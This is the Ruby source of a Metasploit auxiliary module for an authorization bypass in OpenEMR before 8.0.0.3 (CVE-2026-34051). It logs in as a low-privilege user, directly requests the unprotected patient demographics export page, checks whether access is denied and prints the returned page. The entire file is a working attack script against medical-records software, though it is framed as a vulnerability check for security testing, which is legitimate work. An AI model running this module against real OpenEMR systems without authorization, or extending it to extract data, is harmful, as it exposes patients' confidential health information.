##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Import/Export Popup Missing ACL (export_xml.php)',
        'Description' => %q{
          OpenEMR prior to version 8.0.0.3 is vulnerable to an authorization bypass in
          custom/export_xml.php (Export Patient Demographics XML). The endpoint performed
          no server-side authorization check, allowing a non-admin role (such as Front Office)
          to access the export functionality by direct request, even though the UI does not
          offer this feature to such roles. The 8.0.0.3 patch (commit 81c097f) adds
          AclMain::aclCheckCore('patients','demo') along with AccessDeniedHelper. This module
          confirms the vulnerability by authenticating as a low-privilege user and attempting
          to reach the export page, which should be denied on patched versions.
        },
        'Author' => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-34051']
        ],
        'DisclosureDate' => 'Apr 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The low-privilege username', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'The password for the user', '']),
        OptString.new('SITE', [true, 'The OpenEMR site identifier', 'default'])
      ]
    )
  end

  def run
    print_status('Attempting to authenticate as low-privilege user...')

    # Seed the PHP session, then thread the cookie through each request manually
    # (send_request_cgi does not persist cookies across calls here).
    seed = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    cookies = seed ? seed.get_cookies : ''

    login_uri = normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php')

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => login_uri,
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response received from the server during authentication')
      return
    end

    unless res.code == 302 || res.code == 303
      print_error("Authentication failed: unexpected response code #{res.code}")
      return
    end

    location = res.headers['Location'] || ''
    unless location.include?('token_main')
      print_error('Authentication failed: no session token in redirect')
      return
    end

    # OpenEMR regenerates the session id on login; capture the authenticated cookie.
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?
    print_good("Authenticated as low-privilege user '#{datastore['USERNAME']}'")

    print_status('Attempting to access the Export Patient Demographics XML endpoint...')

    export_uri = normalize_uri(target_uri.path, 'custom', 'export_xml.php')

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => export_uri,
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response received from the server when accessing export endpoint')
      return
    end

    print_status("export_xml.php -> HTTP #{res.code}, length=#{res.body.to_s.length}")

    body = res.body.to_s

    fail_markers = ['access denied', 'aclcheckcore', 'not authorized', 'login_screen.php']
    denied = fail_markers.any? { |m| body.downcase.include?(m.downcase) }

    reachable = body.include?('Export Patient Demographics XML') || body.include?('name="export_data"')

    if reachable && !denied
      print_good('CONFIRMED: Low-privilege role reached the Import/Export demographics endpoint')
      print_good('Missing ACL vulnerability present - patch 8.0.0.3 gates this behind patients/demo ACL')

      report_vuln(
        host: rhost,
        port: rport,
        proto: 'tcp',
        name: name,
        info: 'Low-privilege user accessed export_xml.php without proper ACL check',
        refs: references
      )

      print_line
      print_good('[+] File content:')
      print_line(body)
    elsif denied
      print_error('Access denied - target appears to be patched')
    else
      print_error('Not confirmed - unexpected response content')
    end
  end
end